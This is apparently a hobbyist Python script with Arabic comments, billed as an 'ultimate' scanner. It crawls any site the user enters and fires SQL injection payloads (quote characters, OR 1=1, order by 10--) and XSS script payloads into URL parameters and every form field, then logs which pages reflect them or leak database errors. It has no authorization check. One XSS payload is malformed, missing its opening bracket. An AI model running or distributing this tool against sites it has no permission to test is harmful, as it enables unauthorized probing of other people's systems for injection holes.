#فحص مواقع 
#فحص XSS و SQL
#@elkayootelasle

import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin
import time

# تقدر تجدد اتصالات من هنا
HEADERS = {
    'User-Agent': 'Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36'
}

visited_links = set()
found_vulns = []

def log_vulnerability(url, type, details):
    vuln_info = f"[!!!] VULNERABILITY: {type} | Location: {url} | Info: {details}"
    print("\n" + "!"*60 + "\n" + vuln_info + "\n" + "!"*60 + "\n")
    found_vulns.append(vuln_info)
    with open("full_report.txt", "a") as f:
        f.write(vuln_info + "\n")

def sql_injection_test(url):
    """فحص ثغرة SQL Injection بناءً على الأخطاء"""
    # رموز بتسبب أخطاء في قواعد البيانات لو الموقع غير محمي
    sql_payloads = ["'", "''", '"', '""', " OR 1=1", " order by 10--"]
    errors = [
        "you have an error in your sql syntax",
        "warning: mysql_fetch_array()",
        "unclosed quotation mark after the character string",
        "quoted string not properly terminated",
        "oracle error",
        "postgreSQL query error"
    ]

    for payload in sql_payloads:
        # 1. فحص الروابط (URL Parameters)
        target_url = f"{url}?id={payload}" if "?" not in url else f"{url}{payload}"
        try:
            res = requests.get(target_url, headers=HEADERS, timeout=7)
            for error in errors:
                if error in res.text.lower():
                    log_vulnerability(url, "SQL Injection (URL-based)", f"Payload: {payload} | Error found: {error}")
                    return # نكتفي بخطأ واحد للتأكيد
        except:
            pass

def xss_test(url):
    """فحص ثغرة XSS المطور"""
    payloads = ["<script>alert('XSS')</script>", "img src=x onerror=alert(1)>"]
    try:
        res = requests.get(url, headers=HEADERS, timeout=7)
        soup = BeautifulSoup(res.content, "html.parser")
        forms = soup.find_all("form")
        for form in forms:
            action = form.get("action")
            post_url = urljoin(url, action)
            inputs = form.find_all(["input", "textarea"])
            for payload in payloads:
                data = {i.get("name"): payload for i in inputs if i.get("name")}
                test_res = requests.get(post_url, params=data, headers=HEADERS, timeout=7)
                if payload in test_res.text:
                    log_vulnerability(post_url, "XSS (Cross-Site Scripting)", f"Payload: {payload}")
                    break
    except: pass

def crawl_and_scan(target_url, domain):
    if target_url in visited_links or domain not in target_url:
        return
    if any(ext in target_url.lower() for ext in ['.jpg', '.png', '.css', '.js', '.zip']):
        return

    print(f"[*] Scanning & Testing: {target_url}")
    visited_links.add(target_url)
    
    try:
        time.sleep(0.3)
        # تشغيل الفحوصات
        sql_injection_test(target_url)
        xss_test(target_url)
        
        # الزحف لروابط جديدة
        response = requests.get(target_url, headers=HEADERS, timeout=7)
        soup = BeautifulSoup(response.content, "html.parser")
        for link in soup.find_all('a', href=True):
            full_url = urljoin(target_url, link.get('href')).split('#')[0].rstrip('/')
            crawl_and_scan(full_url, domain)
    except: pass

def main():
    print("="*50)
    print("   🚀  ULTIMATE VULN SCANNER (XSS + SQLi)")
    print("="*50)
    target = input("Enter Target URL: ").strip()
    domain = target.split("//")[-1].split("/")[0]
    
    with open("full_report.txt", "w") as f:
        f.write(f"Comprehensive Scan for: {target}\n" + "="*40 + "\n")

    print(f"\n[+] Deep Scanning: {domain}...")
    try:
        crawl_and_scan(target, domain)
    except KeyboardInterrupt:
        print("\n[!] Stopped.")

    print(f"\n--- DONE! Found {len(found_vulns)} vulnerabilities. ---")

if __name__ == "__main__":
    main()
